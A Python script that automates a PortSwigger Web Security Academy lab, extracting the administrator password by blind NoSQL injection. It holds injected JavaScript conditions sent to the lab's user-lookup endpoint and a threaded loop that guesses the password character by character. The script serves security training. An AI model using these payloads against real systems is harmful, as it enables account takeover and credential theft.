# /// script
# requires-python = ">=3.12"
# dependencies = [
#     "requests",
#     "python-dotenv",
#     "playwright",
#     "beautifulsoup4"
# ]
# ///

import requests, string, time, subprocess, sys
from dotenv import load_dotenv; load_dotenv()
from os import getenv
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
from playwright.sync_api import sync_playwright

ACCOUNT_URL = "https://portswigger.net/users/youraccount"
LAB_GENERATOR = "https://portswigger.net/academy/labs/launch/4a6884ba4c15a8785848b9e6bd721f6e7086c5ddfa9e3acce8d35f44effbca30?referrer=%2fweb-security%2fnosql-injection%2flab-nosql-injection-extract-data"

subprocess.run(
    [sys.executable, "-m", "playwright", "install", "chromium"],
    check=True
)

def portswigger_login(session):
    print(f"\n {' '*15} Logging in PortSwigger's platform")
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        context = browser.new_context()
        page = context.new_page()

        page.goto(ACCOUNT_URL)
        submit = page.locator("xpath=/html/body/div/main/section/div/div/div/form/div[3]/button")
        username_field = page.locator("xpath=//*[@id='username']")
        password_field = page.locator("xpath=//*[@id='password']")

        username_field.fill(getenv("username", ""))
        password_field.fill(getenv("password", ""))
        print("Username:", username_field.input_value())
        print("Password filled:", bool(password_field.input_value()))

        submit.click()
        submit.wait_for(state="detached")
        
        # Generating lab
        page.goto(LAB_GENERATOR)
        lab_url = page.url

        # ## Extracting the session cookies to manage the rest of the lab with requests.
        cookies = context.cookies()
        for cookie in context.cookies():
            session.cookies.set(
                cookie["name"],
                cookie["value"],
                domain=cookie["domain"],
                path=cookie["path"]
            )
    print(f"\n{' '*10} PortSwigger login successful and lab generated.\n")

    return lab_url


def lab_login(session, lab_url, user, password):
    print(f"\n {' '*15} Loggin in lab's session\n")
    page = session.get(lab_url+"login")
    soup = BeautifulSoup(page.text,"html.parser")
    csrf = csrf.get("value") if (csrf := soup.find("input", {"name": "csrf"})) else None
    data = {
        "csrf": csrf,
        "username": user,
        "password": password
    }
    response = session.post(lab_url+"login",data=data)

    # Printing username and emails logged in
    soup = BeautifulSoup(response.text, "html.parser")
    account = account.get_text() if(account := soup.find("p", id="username")) else None
    print(f"{' '*15}{account}\n\n")


def get_password(session, endpoint):
    characters = (
            string.ascii_letters
            + string.digits
            + string.punctuation
            + " "
        )

    target_response = {
        "username": "administrator",
        "email": "admin@normal-user.net",
        "role": "administrator"
    }

    password = []
   
    def check_length(i):
        payload = {
            "user": f"administrator' && this.password.length == {i} || 'a'=='b"
        }
        page = session.get(endpoint, params=payload)
        return i, page.json()

    def check_character(i, char):
        payload = {
            "user": f"administrator' && this.password[{i}] == '{char}"
        }
        page = session.get(endpoint, params=payload)
        if page.json() == target_response:
            return char
        return None

    with ThreadPoolExecutor() as executor:
        spaces = 15
        ## Finding password length
        print(f"\n{'='*60}\n{' '*spaces}Fuzzing password length")
        results = executor.map(check_length, range(30))

        for i, response in results:
            if response == target_response:
                print(f"\n {' '*spaces} Length: {i} characters \n{'='*60}\n")
                pass_length = i
        
        ## Finding password characters
        print(f"\n{'='*60}\n {' '*spaces}Fuzzing password's characters")
        for i in range(pass_length):

            futures = [
                executor.submit(check_character, i, char)
                for char in characters
            ]

            for future in as_completed(futures):
                result = future.result()

                if result is not None:
                    password.append(result)

                    # Cancel requests that haven't started.
                    for f in futures:
                        f.cancel()

                    break

        password = "".join(password)
    
    print(f"\n{' '*spaces}Password: {password}\n{'='*60}\n\n")

    return password


def main():
    with requests.Session() as lab:
        # Portswigger login -> returns lab url
        lab_url = portswigger_login(lab)

        # Authenticating session as "wiener" to be able to use /user/lookup endpoint
        lab_login(lab, lab_url, "wiener", "peter")

        # Endpoint to attack
        endpoint = lab_url + "user/lookup"

        # Getting the password
        password = get_password(lab, endpoint)

        # Final login, prints the user logged on console
        lab_login(lab, lab_url, "administrator", password)

        # Showing the browser with the solved banner on the lab session
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=False)
            page = browser.new_page()
            page.goto(lab_url)
            time.sleep(10)
     

if __name__ == "__main__":
    main()
